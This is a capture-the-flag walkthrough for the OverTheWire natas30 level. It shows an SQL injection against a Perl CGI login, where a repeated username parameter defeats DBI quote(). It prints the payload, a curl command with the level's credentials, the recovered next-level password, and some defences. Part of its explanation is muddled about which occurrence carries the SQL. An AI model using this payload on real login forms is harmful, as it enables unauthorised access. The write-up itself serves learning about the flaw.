INSTRUCTION:

http://natas30.natas.labs.overthewire.org
username: natas30   password: wie9iexae0Daihohv8vuu3cei9wahf0e
A login form (username + password), backend is PERL again. "View sourcecode" available. Goal: natas31 password.

SOLUTION:

source: it logs in via Perl DBI and it DOES try to be safe, it runs my inputs through $dbh->quote() before putting them in the query. so plain SQLi looks blocked. but it pulls the params like this:
  my $user = $q->param('username');
and uses them in: ... WHERE username = ".$dbh->quote($user)."  ...

the bug is a Perl CGI quirk (see security.stackexchange.com/a/175872): if a parameter appears MORE THAN ONCE in the request, $q->param() in list context returns an ARRAY. when an array(ref) is handed to DBI's quote(), the quoting is bypassed/mis-applied, the value goes through UNescaped. so i send username TWICE and the second occurrence sneaks raw SQL past quote().

i POST username twice:
  username='abc' OR 1=1 -- &username=4&password=abc123
url-encoded:
  username=%27abc%27+OR+1%3d1+--+&username=4&password=abc123

  curl http://natas30.natas.labs.overthewire.org/index.pl -u natas30:wie9iexae0Daihohv8vuu3cei9wahf0e \
       --data "username=%27abc%27+OR+1%3d1+--+&username=4&password=abc123"

the OR 1=1 makes login succeed and it returns the natas31 user row, prefixed by "natas31":
natas31hay7aecuungiuKaezuathuk9biin0pu1
strip the "natas31" label and i have it.

password for natas31:
hay7aecuungiuKaezuathuk9biin0pu1

KNOWLEDGE:

context matters in Perl CGI: param('x') gives a scalar for one value but a LIST/array when 'x' is repeated. that array, passed to DBI->quote(), defeats the escaping (quote expects a scalar), so a repeated parameter turns a "safe" quoted query back into SQL injection. this is a HTTP parameter pollution + language-quirk combo. defences: force scalar context (my ($user) = $q->param('username') or scalar $q->param), validate input types, and prefer real placeholders ($dbh->prepare("... = ?")) over quote().
